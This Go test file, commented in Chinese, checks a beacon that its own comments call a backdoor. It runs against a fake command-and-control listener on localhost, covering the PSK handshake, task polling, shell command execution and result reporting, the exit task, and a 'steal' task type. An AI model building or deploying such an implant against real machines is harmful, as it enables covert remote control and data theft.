package main

import (
	"context"
	"errors"
	"net"
	"strings"
	"testing"
	"time"

	"xuantong/tcpproto"
)

// fakeListener 是一台最小的监听器：只服务「一条任务 + 一个结果」，
// 用来验证后门的握手、领任务、回报与退出语义，不依赖 listener 模块。
type fakeListener struct {
	ln       net.Listener
	task     *tcpproto.Task
	results  chan tcpproto.Result
	acks     chan tcpproto.ResultAck
	sessions int
}

// startFakeListener 起假监听器；task 为 nil 表示队列恒空。
func startFakeListener(t *testing.T, task *tcpproto.Task) *fakeListener {
	t.Helper()
	psk, err := tcpproto.ParsePSK(testPSKHex)
	if err != nil {
		t.Fatal(err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	fl := &fakeListener{ln: ln, task: task, results: make(chan tcpproto.Result, 4), acks: make(chan tcpproto.ResultAck, 4)}
	t.Cleanup(func() { _ = ln.Close() })
	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			fl.sessions++
			go fl.serve(conn, psk)
		}
	}()
	return fl
}

// serve 处理一条后门连接。
func (f *fakeListener) serve(conn net.Conn, psk []byte) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))

	typ, payload, err := tcpproto.ReadPlainFrame(conn)
	if err != nil || typ != tcpproto.FrameHello {
		return
	}
	hello, err := tcpproto.ParseHello(psk, payload)
	if err != nil {
		return
	}
	ack, err := tcpproto.NewHelloAck("fake-session", time.Now())
	if err != nil {
		return
	}
	ackBody, err := ack.Encode(psk, hello.NonceC)
	if err != nil {
		return
	}
	if err := tcpproto.WritePlainFrame(conn, tcpproto.FrameHelloAck, ackBody); err != nil {
		return
	}
	sess, err := tcpproto.NewSessionKeys(psk, hello.NonceC, ack.NonceS, tcpproto.SideListener)
	if err != nil {
		return
	}

	delivered := false
	for {
		if err := conn.SetDeadline(time.Now().Add(20 * time.Second)); err != nil {
			return
		}
		typ, body, err := sess.Read(conn, false)
		if err != nil {
			return
		}
		switch typ {
		case tcpproto.FramePoll:
			var reply tcpproto.PollAck
			if !delivered && f.task != nil {
				reply.Task = f.task
				delivered = true
			}
			encoded, err := reply.Encode()
			if err != nil {
				return
			}
			if err := sess.Write(conn, tcpproto.FramePollAck, encoded); err != nil {
				return
			}
		case tcpproto.FrameResult:
			res, err := tcpproto.DecodeResult(body)
			if err != nil {
				return
			}
			f.results <- res
			rac, err := tcpproto.ResultAck{TaskID: res.TaskID, Token: res.Token}.Encode()
			if err != nil {
				return
			}
			f.acks <- tcpproto.ResultAck{TaskID: res.TaskID, Token: res.Token}
			if err := sess.Write(conn, tcpproto.FrameResultAck, rac); err != nil {
				return
			}
		default:
			return
		}
	}
}

// newTestBeaconFor 指向假监听器。
func newTestBeaconFor(t *testing.T, addr string) *beacon {
	t.Helper()
	b, err := newBeacon(&config{ListenerAddr: addr, PSK: testPSKHex, SleepSeconds: 1, JitterPercent: 0})
	if err != nil {
		t.Fatal(err)
	}
	return b
}

// TestRunSessionOnce 校完整一次往返：握手 → 领任务 → 执行 → 回报 → 退出。
func TestRunSessionOnce(t *testing.T) {
	task := &tcpproto.Task{ID: "task-1", Type: tcpproto.TaskCommand, Token: 123456789, Content: []byte("echo beacon-ok")}
	fl := startFakeListener(t, task)
	b := newTestBeaconFor(t, fl.ln.Addr().String())

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	if err := b.runSession(ctx, true); err != nil {
		t.Fatalf("会话应当正常结束：%v", err)
	}

	select {
	case res := <-fl.results:
		if res.TaskID != "task-1" || res.Token != 123456789 {
			t.Fatalf("结果未原样回带任务标识/令牌：%+v", res)
		}
		if res.Status != tcpproto.StatusOK {
			t.Fatalf("任务应当成功：%+v", res)
		}
		if !strings.Contains(string(res.Output), "beacon-ok") {
			t.Fatalf("结果正文不符：%q", res.Output)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("没有收到结果")
	}
}

// TestRunSessionUnsupportedTask 校未知类型照样回报「不支持该功能」。
func TestRunSessionUnsupportedTask(t *testing.T) {
	task := &tcpproto.Task{ID: "task-x", Type: "0xB9", Token: 7, Content: []byte("steal|4")}
	fl := startFakeListener(t, task)
	b := newTestBeaconFor(t, fl.ln.Addr().String())

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	if err := b.runSession(ctx, true); err != nil {
		t.Fatalf("会话应当正常结束：%v", err)
	}
	select {
	case res := <-fl.results:
		if res.Status != tcpproto.StatusUnsupported || string(res.Output) != tcpproto.UnsupportedNotice {
			t.Fatalf("未知类型回报不符：%+v", res)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("没有收到结果")
	}
}

// TestRunSessionExitTask 校 0x001 领到后回执并让循环以「下线」结束。
func TestRunSessionExitTask(t *testing.T) {
	task := &tcpproto.Task{ID: "task-exit", Type: tcpproto.TaskExit, Token: 9}
	fl := startFakeListener(t, task)
	b := newTestBeaconFor(t, fl.ln.Addr().String())

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	err := b.runSession(ctx, false)
	if !errors.Is(err, errExitRequested) {
		t.Fatalf("0x001 应当以 errExitRequested 结束：%v", err)
	}
	select {
	case res := <-fl.results:
		if res.TaskID != "task-exit" {
			t.Fatalf("下线任务结果不符：%+v", res)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("没有收到下线回执")
	}
	// runLoop 把 errExitRequested 当作正常结束。
	if err := b.runLoop(ctx, false); err != nil {
		t.Fatalf("runLoop 应当正常返回：%v", err)
	}
}

// TestHandshakeRejectsWrongPSK 校 PSK 不匹配时握手失败（监听器回 ERROR 帧）。
func TestHandshakeRejectsWrongPSK(t *testing.T) {
	task := &tcpproto.Task{ID: "t", Type: tcpproto.TaskCommand}
	fl := startFakeListener(t, task)
	// 用与服务端不同的 PSK 装配后门。
	wrong := "ff0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f"
	b, err := newBeacon(&config{ListenerAddr: fl.ln.Addr().String(), PSK: wrong, SleepSeconds: 1})
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	err = b.runSession(ctx, true)
	if err == nil {
		t.Fatal("错误 PSK 应当握手失败")
	}
	// 服务端在读 HELLO 时 MAC 校验失败会直接断开，后门应看到读错误。
	if !strings.Contains(err.Error(), "HELLO_ACK") && !strings.Contains(err.Error(), "POLL") {
		t.Logf("错误信息（可接受）：%v", err)
	}
}

// TestPollIntervalFloor 校 sleep 很小时仍至少有 1 秒轮询间隔（不打满监听器）。
func TestPollIntervalFloor(t *testing.T) {
	if pollIntervalFloor < time.Second {
		t.Fatalf("轮询间隔下限过低：%s", pollIntervalFloor)
	}
	if minBackoff > maxBackoff || minBackoff <= 0 {
		t.Fatalf("退避区间配置不合理：%s..%s", minBackoff, maxBackoff)
	}
}

// TestReportRejectedAck 校监听器返回非 0 回执时后门记录但不崩溃。
func TestReportRejectedAck(t *testing.T) {
	psk, err := tcpproto.ParsePSK(testPSKHex)
	if err != nil {
		t.Fatal(err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go func() {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		defer conn.Close()
		_ = conn.SetDeadline(time.Now().Add(10 * time.Second))
		typ, payload, err := tcpproto.ReadPlainFrame(conn)
		if err != nil || typ != tcpproto.FrameHello {
			return
		}
		hello, err := tcpproto.ParseHello(psk, payload)
		if err != nil {
			return
		}
		ack, _ := tcpproto.NewHelloAck("s", time.Now())
		body, _ := ack.Encode(psk, hello.NonceC)
		_ = tcpproto.WritePlainFrame(conn, tcpproto.FrameHelloAck, body)
		sess, err := tcpproto.NewSessionKeys(psk, hello.NonceC, ack.NonceS, tcpproto.SideListener)
		if err != nil {
			return
		}
		// 派发一条任务，然后对结果回执 code=1（模拟令牌不匹配）。
		typ, _, err = sess.Read(conn, false)
		if err != nil || typ != tcpproto.FramePoll {
			return
		}
		task := &tcpproto.Task{ID: "t-rej", Type: tcpproto.TaskCommand, Token: 5, Content: []byte("echo x")}
		reply, _ := tcpproto.PollAck{Task: task}.Encode()
		if err := sess.Write(conn, tcpproto.FramePollAck, reply); err != nil {
			return
		}
		// 任务在执行单元里跑，后门会继续 POLL 维持心跳——这里必须容忍
		// 中途来的 POLL（回一个空 POLL_ACK），否则会把正常心跳当成协议错。
		for {
			typ, payload, err = sess.Read(conn, false)
			if err != nil {
				return
			}
			switch typ {
			case tcpproto.FramePoll:
				empty, _ := tcpproto.PollAck{}.Encode()
				if err := sess.Write(conn, tcpproto.FramePollAck, empty); err != nil {
					return
				}
			case tcpproto.FrameResult:
				res, _ := tcpproto.DecodeResult(payload)
				rac, _ := tcpproto.ResultAck{TaskID: res.TaskID, Token: res.Token, Code: 1}.Encode()
				_ = sess.Write(conn, tcpproto.FrameResultAck, rac)
				return
			default:
				return
			}
		}
	}()

	b := newTestBeaconFor(t, ln.Addr().String())
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	if err := b.runSession(ctx, true); err != nil {
		t.Fatalf("回执异常不应让会话崩溃：%v", err)
	}
}
